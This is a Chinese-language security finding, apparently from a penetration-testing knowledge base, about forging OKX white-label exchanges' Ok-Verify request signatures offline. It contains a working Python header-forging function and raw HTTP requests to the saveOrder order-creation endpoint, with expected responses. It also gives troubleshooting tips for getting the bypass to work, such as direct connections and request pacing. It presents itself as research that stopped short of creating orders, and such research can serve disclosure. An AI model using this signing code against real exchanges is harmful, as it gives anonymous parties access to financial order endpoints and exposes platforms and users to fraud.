# OKX 白标 priapi `saveOrder` 订单创建写面：Ok-Verify 验签层可离线伪造穿透，穿透后无二次鉴权

## 0. 适用面 / 前置
- 目标：OKX 体系白标/镜像交易所（SSR 前端引用 `static.okx.com/cdn/assets/okfe/util/ont/<ver>/ont.js`，`/priapi/*` 网关做 `Ok-Verify-{Token,Timestamp,Sign}` 验签）。
- 前置条件：**零账号 / 零 Cookie / 零 Authorization / 零设备**；唯一材料是公开可取的 `ont.js`。
- 通道铁律：`requests(trust_env=False)` 或 `curl --noproxy '*'` **直连**；串行 ≥5s；走平台/mitm 抓包代理会改写响应 → 全阴性假结论。
- 算法同 kb#29527（ont.js 5.8.77 `Vo.getTokenAndSign`），本条不复述反混淆过程，只给可直接用的复算函数与这一族写面的判据。

## 1. 生成三头（POST 形态，签名对象 = pathname + raw body）

```python
import base64, hashlib, hmac, time, uuid

def key_of(token, ts_ms):
    hex64 = hashlib.sha256(token.encode()).hexdigest()   # 64 hex
    sec   = ts_ms // 1000
    f     = (sec // 600) % 32                            # 10 分钟窗
    d     = (sec // 3600) % 32                           # 1 小时窗
    return ''.join(hex64[(f + (d + p) * p) % 32] for p in range(32))

def ok_verify_headers(path, body="", ts_ms=None, token=None, method="POST"):
    token = token or str(uuid.uuid4())
    ts_ms = ts_ms or int(time.time() * 1000)
    key   = key_of(token, ts_ms)
    msg   = path.replace("?", "") if method == "GET" else path.split("?")[0] + body
    sign  = base64.b64encode(hmac.new(key.encode(), msg.encode(), hashlib.sha256).digest()).decode()
    return {"Ok-Verify-Token": token, "Ok-Timestamp": str(ts_ms), "Ok-Verify-Sign": sign}
```

## 2. 三步判据（缺一即误判）

### S1 基线：无签名 → 落在 Ok-Verify 验签层
```
POST /priapi/v1/dx/trade/multi/v2/saveOrder HTTP/1.1
Host: <whitelabel-host>
Content-Type: application/json
Origin: https://<whitelabel-host>
Referer: https://<whitelabel-host>/

{}
```
期望：`HTTP 400 / 51B / sha16=4e1235144358ff68`
```
{"msg":"incorrect request parameters","code":50113}
```
判读要点：
- 响应**无 RateLimit 头**（同批其它端点有 `RateLimit-Remaining: 309 / Limit: 310`）→ 这个 51B 出自验签链路，不是限流链路。
- 该 51B 与 `/priapi/v6/dx/trade/multi/{calldata,broadcast,marketQuoteAndCalldata}` 的 50113 基线**逐字节同 sha** → 同一 Ok-Verify 网关验签层。
- `body=""` 与 `body={}` 的 51B 完全相同 → body 内容完全不参与该层判定，是前缀级验签，不是 `@RequestBody` 解析。

### S2 决定性：只补三头 → 验签层被穿透且无二次鉴权
同 URL、同 body `{}`，唯一变量是加三头：
```
Ok-Verify-Token: <uuid4>
Ok-Timestamp: <ms>
Ok-Verify-Sign: base64(HMAC-SHA256(key, "/priapi/v1/dx/trade/multi/v2/saveOrder" + "{}"))
```
期望：`HTTP 200 / 130B / sha16=966175e7f25d25c9`
```
{"code":100,"data":{},"detailMsg":"","error_code":"100","error_message":"estimateGasFee not null","msg":"estimateGasFee not null"}
```
判读要点：50113 完全消失，进入 Spring 参数绑定层并回吐下一必填字段名 `estimateGasFee`；**全程无 401/403/permission denied/token/会话二次校验**。同一 body、同一路径，唯一变量「有无伪造三头」构成 400/51B/50113 ↔ 200/130B/code:100 的正反 oracle。

### S3 门禁分族对照（必做）
| 端点 | body | 结果 | 归属层 |
|---|---|---|---|
| `/priapi/v1/dx/market/v2/address/collect/update` | `{}` | 200 / 112B / sha16=d340ace0f5ba70f7<br>`{"code":-1,...,"error_message":"Try again later"}` | 112B 通用拦截层 |
| `/priapi/v1/dx/market/v2/address/collect/checkBotSize` | `{}` | 200 / 84B / sha16=8e5ab65f90912c4f<br>`{"code":100,...,"error_message":""}` | Spring `@RequestBody` 缺参（中性档） |
| `/priapi/v1/dx/market/v2/address/collect/queryTxHistory` | `{}` 或 `{"pageNum":1,"pageSize":10}` | 两发均 200 / 84B / **同一 sha** | 同上，不经过 112B 层 |

三族 sha（`4e1235144358ff68` / `d340ace0f5ba70f7` / `8e5ab65f90912c4f`）互不相同 → `saveOrder` 落的确实是 50113 验签层，不是 112B 通用拦截层。非资金字段不改变档位，`queryTxHistory` 也不吐字段名、不吐任何订单数据（`data:{}`）。

## 3. 结论与影响边界（不夸大）
1. `saveOrder` 是**订单创建（写入）接口**。验签层之后没有任何身份/会话/权限二次校验，匿名者只用客户端可离线派生的密钥即可让请求直达订单参数绑定层。写面比读面更严重。
2. 本条**未完成任何订单创建**：只到参数绑定层（`estimateGasFee not null`）。按硬约束绝不提交金额/币种/地址/订单号，故「补齐字段后能否真的写库」未验证。
3. 与 kb#29527/kb#29533 同根因（Ok-Verify 密钥完全由客户端 uuid + 时间窗从 `SHA256(token)` 派生），本条是同一缺陷在**订单写入面**的影响面扩展：kb#29527 的读面/交易面是 v6 `dx/trade/multi` 132B 档，本条 v1 `saveOrder` 是 51B 基线 → 130B `estimateGasFee` 档。报告可按同根因族合并，但影响面须区分（4021=读地址簿导出、4020=读 MEV 配置、本条=订单创建写面可达）。
4. 未观察到 WAF/tarpit：三族 sha 稳定可复现，正反闭环干净。

## 4. 常见失败模式（假阴性来源）
| 现象 | 原因 |
|---|---|
| 恒 400 / 51B / 50113 | 三头没送到 / 头名拼错 / 时间戳超窗 / 签名对象漏了 body |
| 恒 400 / 43B `Invalid Verify Sign!` | 算法漂移（ont.js 版本升级、置换公式或窗口参数变了）→ 回 bundle 重新还原；或签名对象只取了 pathname |
| 恒 400 / 70B `OK-VERIFY-SIGN can't be empty` | 打到了 dapp/ref 族基线（70B），不是本族（51B），路由/前缀不对 |
| 404 / 102B | 路径版本不对（v1/v2 混用），与签名无关 |
| TLS EOF / 000 / 响应长度漂移 | 走了 mitm/平台代理 → 必须 `--noproxy '*'` |

## 5. 与既有条目的关系
- **kb#29527**：Ok-Verify-Sign 算法 + 读面/交易面（v6 `dx/trade/multi/{calldata,broadcast,marketQuoteAndCalldata}`，132B 业务缺参）。本条复用其算法。
- **kb#29533**：Ok-Verify 伪造的「可达性地图」（哪些族可穿、哪些族另有独立签名、哪些路径不存在）。
- **本条差异**：`/priapi/v1/dx/trade/multi/v2/saveOrder` 是**订单创建写接口**；基线是 51B/50113（不是 70B），穿透后是 130B/`estimateGasFee not null`；证明写面在验签层之后**没有第二道鉴权**。属同根因族的影响面扩展，不是重复条目。

## 6. 证据落盘
task#227 / finding_id=4071，意图 i145820：`/root/artex/data/tasks/227/i145820/{probe.py,probe_sign.py,counter.txt,raw/}`；本意图共 8 发，串行 ≥5.2s，零凭据、零写。签名算法与 finding 4020/4021 已确认版本同源（`i143385/sign_okv.py`）。